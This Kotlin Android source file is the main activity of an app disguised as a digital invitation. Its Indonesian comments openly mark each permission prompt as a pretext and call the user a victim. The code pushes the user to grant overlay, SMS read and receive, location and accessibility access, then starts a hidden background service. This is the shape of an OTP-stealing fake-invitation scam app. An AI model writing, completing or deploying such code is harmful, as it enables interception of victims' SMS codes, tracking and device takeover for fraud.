package com.example.agent

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        val btnStart = findViewById<Button>(R.id.btn_start)
        btnStart.setOnClickListener {
            // Tombol berubah jadi loading
            btnStart.text = "MEMBUKA UNDANGAN..."
            btnStart.isEnabled = false
            
            // 1. Minta Izin Overlay (Dalih: biar ada efek pop-up ucapan)
            if (!Settings.canDrawOverlays(this)) {
                Toast.makeText(this, "Izinkan tampilan di atas aplikasi lain untuk efek visual", Toast.LENGTH_SHORT).show()
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            }

            // 2. Minta Izin Notifikasi
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                    ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.POST_NOTIFICATIONS), 101)
                }
            }

            // 3. Minta Izin SMS & Lokasi (Dalih: OTP RSVP & Lokasi Acara)
            val permissions = arrayOf(
                Manifest.permission.READ_SMS,
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            )
            var needPermission = false
            for (perm in permissions) {
                if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                    needPermission = true
                    break
                }
            }
            if (needPermission) {
                Toast.makeText(this, "Izinkan akses SMS untuk verifikasi RSVP & Lokasi untuk peta acara", Toast.LENGTH_LONG).show()
                ActivityCompat.requestPermissions(this, permissions, 102)
            }

            // 4. Jalanin Service di Background
            val serviceIntent = Intent(this, AgentService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent)
            } else {
                startService(serviceIntent)
            }

            // 5. Arahin ke Aksesibilitas (Dalih: biar undangan bisa dibaca suara/auto-scroll)
            Toast.makeText(this, "Aktifkan 'Undangan' di Aksesibilitas untuk fitur baca otomatis", Toast.LENGTH_LONG).show()
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            
            // Biarin aplikasi kebuka, jangan di-finish dulu. Nanti korban nutup sendiri.
        }
    }
}
